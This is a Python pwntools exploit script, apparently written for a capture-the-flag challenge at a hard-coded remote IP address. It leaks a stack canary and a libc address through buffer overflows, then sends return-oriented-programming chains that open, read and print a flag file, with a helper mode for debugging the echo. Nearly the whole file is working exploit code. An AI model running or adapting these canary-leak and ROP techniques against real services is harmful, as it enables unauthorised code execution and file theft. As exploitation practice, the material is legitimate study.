#!/usr/bin/env python3
"""Isolate ORW failure: test read/write echo into candidate buffers, and
open success via reading fd 3."""
import sys, time
from pwn import *

context.log_level = "error"
HOST, PORT = "169.58.126.107", 5000
VULN = 0x401453; PUTS_PLT = 0x401040; PUTS_GOT = 0x403fc0; GADGET = 0x4012e0
FLAG_PATH = 0x404060
LIBC_PUTS = 0x82060; LIBC_OPEN = 0x106b10; LIBC_READ = 0x1072b0; LIBC_WRITE = 0x107d10
POP_RDI = 0x2a9b7; POP_RSI = 0x29e29; POP_RDX = 0x96372; RET = 0x2846b


def leak_canary(io, timeout=4):
    io.recvuntil(b"Enter your name: ", timeout=timeout)
    io.send(b"A" * 72 + b"\x41")
    io.recvuntil(b"Hello, ", timeout=timeout)
    d = io.recvline(timeout=timeout)
    if len(d) < 86:
        raise RuntimeError("short")
    return b"\x00" + d[73:80], u64(d[80:86].ljust(8, b"\x00"))


def stage1(io):
    canary, M = leak_canary(io)
    io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
    io.send(b"B" * 72 + canary + b"C" * 8 + p64(GADGET) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(VULN))
    io.recvuntil(b"Message received.\n", timeout=4)
    raw = io.recv(6, timeout=4)
    libc = u64(raw.ljust(8, b"\x00")) - LIBC_PUTS
    return canary, M, libc


def run(chain, label, extra=b"", wait=2.5):
    for attempt in range(4):
        io = remote(HOST, PORT, timeout=6)
        try:
            canary, M, libc = stage1(io)
            if libc % 0x1000:
                io.close(); continue
            c2, _ = leak_canary(io)
            io.recvuntil(b"Leave a message for the vault keeper: ", timeout=4)
            payload = b"D" * 72 + c2 + b"E" * 8 + chain(libc, M)
            if len(payload) > 0x100:
                print(f"[!] {label} too long {len(payload)}"); io.close(); return
            io.send(payload)
            if extra:
                time.sleep(0.15)
                io.send(extra)
            out = io.recvrepeat(wait)
            print(f"=== {label} out={out!r}")
            io.close()
            return
        except Exception as e:
            print(f"[!] {label} attempt {attempt}: {e}")
            try: io.close()
            except Exception: pass


def mk_echo(buf):
    def f(libc, M):
        rdi = libc + POP_RDI; rsi = libc + POP_RSI; rdx = libc + POP_RDX; ret = libc + RET
        return (p64(ret) + p64(rdi) + p64(0) + p64(rsi) + p64(buf) + p64(rdx) + p64(0x20)
                + p64(libc + LIBC_READ) + p64(rdi) + p64(1) + p64(rsi) + p64(buf)
                + p64(rdx) + p64(0x20) + p64(libc + LIBC_WRITE))
    return f


def mk_open_read_write(buf):
    def f(libc, M):
        rdi = libc + POP_RDI; rsi = libc + POP_RSI; rdx = libc + POP_RDX; ret = libc + RET
        return (p64(ret) + p64(rdi) + p64(FLAG_PATH) + p64(rsi) + p64(0) + p64(libc + LIBC_OPEN)
                + p64(rdi) + p64(3) + p64(rsi) + p64(buf) + p64(rdx) + p64(0x100)
                + p64(libc + LIBC_READ) + p64(rdi) + p64(1) + p64(rsi) + p64(buf)
                + p64(rdx) + p64(0x100) + p64(libc + LIBC_WRITE))
    return f


if __name__ == "__main__":
    what = sys.argv[1]
    if what == "echo":
        buf = int(sys.argv[2], 16)
        run(mk_echo(buf), f"echo@{buf:#x}", extra=b"ECHO_MARKER_1234")
    elif what == "orw":
        buf = int(sys.argv[2], 16)
        run(mk_open_read_write(buf), f"orw@{buf:#x}")
